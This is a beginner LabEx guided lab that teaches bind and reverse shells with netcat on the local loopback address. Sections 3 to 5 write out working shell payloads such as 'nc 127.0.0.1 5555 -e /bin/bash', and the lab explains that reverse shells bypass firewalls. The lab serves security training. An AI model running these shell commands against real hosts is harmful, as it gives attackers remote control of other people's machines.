# Bind and Reverse Shell Payloads

| | |
|---|---|
| Type | Guided Lab |
| Level | Beginner |
| Time | 20 min |
| Access | Free |
| Content here | Full |
| In courses | none (skill tree only) |
| Skills | Network Security, Network Connection Inspection, Command Execution, Attack Surface, Background Jobs, Environment Variables, Environment Variables |
| Lab page | [https://labex.io/labs/linux-bind-and-reverse-shell-payloads-656169](https://labex.io/labs/linux-bind-and-reverse-shell-payloads-656169) |

> In this lab, you will deeply understand the critical difference between Bind Shells and Reverse Shells by configuring and executing both payload types to see how connections are established.

## Steps

1. Introduction
2. Understand Payload Types (show payloads) *(checked)*
3. Configure a Bind Shell Payload *(checked)*
4. Configure a Reverse Shell Payload *(checked)*
5. Set up Local Listeners (LHOST/LPORT) *(checked)*
6. Summary

---

## 1. Introduction

Welcome to the Bind and Reverse Shell Payloads lab. In the field of cybersecurity, gaining remote access to a system is a fundamental concept. This access is typically achieved using "shells," which provide a command-line interface to the remote system.

There are two primary methods for establishing this connection: Bind Shells and Reverse Shells. Understanding the difference between them is critical for both offensive security (penetration testing) and defensive security (firewall configuration and incident response). In this lab, you will use `netcat` (often referred to as the "Swiss Army knife" of networking) to simulate and interact with both types of payloads directly within your environment.

The most important distinction is who initiates the connection. That single design choice determines which side needs to be reachable and which network controls are likely to interfere.

## 2. Understand Payload Types (show payloads)

In this step, we will explore the theoretical differences between a Bind Shell and a Reverse Shell, and prepare our workspace.

A **Bind Shell** occurs when the target machine opens a communication port and waits for the attacker to connect to it. Think of it like a server waiting for a client. The target "binds" a shell (like `/bin/bash`) to a specific port. The attacker then actively connects to that port to gain control. This method often fails in real-world scenarios because firewalls typically block incoming connections to unexpected ports.

This is conceptually simple but operationally fragile, because it assumes the attacker can reach the target's new listening port directly.

A **Reverse Shell** is the opposite. The attacker opens a communication port on their own machine and waits. The target machine is then forced to actively connect *back* to the attacker's machine. Because firewalls generally allow outgoing traffic (like browsing the web), reverse shells are much more successful at bypassing network restrictions.

That is why reverse shells dominate real-world payload design: they align better with common outbound-allowed network policies.

Let's verify our `netcat` tool is ready. We will use `nc` to create our shells. Run the following command to view the help menu for `netcat`:

```bash
nc -h
```

You should see an output similar to this, which includes the `-e` flag. The `-e` flag is crucial because it allows us to execute a program (like a bash shell) after a connection is established:

```plaintext
[v1.10-47]
connect to somewhere:   nc [-options] hostname port[s] [ports] ...
listen for inbound:     nc -l -p port [-options] [hostname] [port]
options:
...
        -e prog                 program to exec after connect [dangerous!!]
...
```

To solidify your understanding, let's create a quick notes file in your project directory. Use the `echo` command to write a brief summary into a file named `payload_notes.txt`:

```bash
echo "Bind Shell: Attacker connects to Target. Reverse Shell: Target connects to Attacker." > ~/project/payload_notes.txt
```

You can view the contents of your new file using the `cat` command:

```bash
cat ~/project/payload_notes.txt
```

*This step is checked by the lab.*

## 3. Configure a Bind Shell Payload

In this step, you will configure and connect to a Bind Shell. We will simulate both the "target" and the "attacker" on your current machine.

First, we need to set up the target. The target will use `netcat` to listen on a specific port and bind a bash shell to it. We will use port `4444`. We will add an ampersand `&` at the end of the command to run it in the background, allowing us to continue using the same terminal.

Execute the following command to start the Bind Shell listener:

```bash
nc -lvp 4444 -e /bin/bash &
```

Let's break down this command. The `-l` flag sets it to listen mode for inbound connections, while the `-v` flag enables verbose mode to provide more detailed output. The `-p 4444` argument specifies the local port to listen on, which in this case is 4444. The `-e /bin/bash` parameter is crucial as it executes the bash shell as soon as a connection is made. Finally, the `&` symbol runs the entire process in the background.

You should see output indicating that `netcat` is listening:

```plaintext
listening on [any] 4444 ...
```

Now, act as the attacker. You will connect to the target's open port. Since the target is your own machine, you will connect to the local loopback address `127.0.0.1`.

Run the following command to connect to the Bind Shell:

```bash
nc 127.0.0.1 4444
```

You will see a connection message. You are now interacting with the bash shell bound to port 4444. Your terminal prompt might not change, but the commands you type are now being executed through the `netcat` connection.

Try running a simple command to verify your access:

```bash
whoami
```

It should output `labex`. Now, type `exit` to close the bind shell connection and return to your normal terminal session:

```bash
exit
```

*This step is checked by the lab.*

## 4. Configure a Reverse Shell Payload

In this step, you will configure a Reverse Shell. This is the more common and practical method in real-world scenarios. Here, the attacker sets up a listener, and the target executes a payload that connects back to the attacker.

To make the connection flow easier to understand, use two terminal windows or tabs for this step. Terminal 1 will act as the attacker, and Terminal 2 will act as the target.

First, in **Terminal 1**, start the attacker listener on port `5555`:

```bash
nc -lvp 5555
```

Leave that listener running. Next, in **Terminal 2**, act as the target and execute the reverse shell payload:

```bash
nc 127.0.0.1 5555 -e /bin/bash
```

As soon as the second command runs, Terminal 1 should show output indicating a successful connection from the target:

```plaintext
listening on [any] 5555 ...
connect to [127.0.0.1] from localhost [127.0.0.1] 52348
```

You have successfully caught a reverse shell! The target reached out to your listening port. Just like before, you can now execute commands.

Verify your connection by listing the contents of the current directory:

```bash
ls
```

You should see the `payload_notes.txt` file you created earlier. Once you are done, type `exit` to close the reverse shell connection:

```bash
exit
```

*This step is checked by the lab.*

## 5. Set up Local Listeners (LHOST/LPORT)

In professional penetration testing frameworks like Metasploit, you will frequently encounter the terms `LHOST` and `LPORT`. The `LHOST` (Local Host) refers to the IP address of the attacker's machine, which is the machine listening for the connection. The `LPORT` (Local Port) refers to the specific port on the attacker's machine that is actively listening for that incoming connection.

In this step, you will use Linux environment variables to make those values easier to reuse. Again, use two terminal windows or tabs so the attacker listener and the target payload stay separate.

First, in **Terminal 1**, define the `LHOST` variable. Since we are testing locally, we will use the loopback address:

```bash
export LHOST=127.0.0.1
```

Next, define the `LPORT` variable. We will use port `6666` for this final exercise:

```bash
export LPORT=6666
```

You can verify that these variables are set correctly using the `echo` command:

```bash
echo "Listening on IP: $LHOST and Port: $LPORT"
```

Now start the listener in **Terminal 1**:

```bash
nc -lvp $LPORT
```

Then move to **Terminal 2** and define the same variables there:

```bash
export LHOST=127.0.0.1
```

```bash
export LPORT=6666
```

Use those variables to execute the reverse shell payload from **Terminal 2**:

```bash
nc "$LHOST" "$LPORT" -e /bin/bash
```

Back in Terminal 1, you will see the connection established on port 6666:

```plaintext
listening on [any] 6666 ...
connect to [127.0.0.1] from localhost [127.0.0.1] 48112
```

You are now connected via the reverse shell using dynamic variables. Run a command to verify:

```bash
pwd
```

Finally, exit the shell to complete the exercise:

```bash
exit
```

*This step is checked by the lab.*

## 6. Summary

Congratulations! In this lab, you have successfully explored the mechanics of Bind and Reverse Shells. You learned that Bind Shells require the attacker to connect to the target, while Reverse Shells require the target to connect back to the attacker, making them highly effective against firewalls. You also practiced configuring these payloads using `netcat` and learned how to utilize `LHOST` and `LPORT` environment variables to dynamically set up local listeners. These foundational concepts are essential for understanding network security and payload delivery.

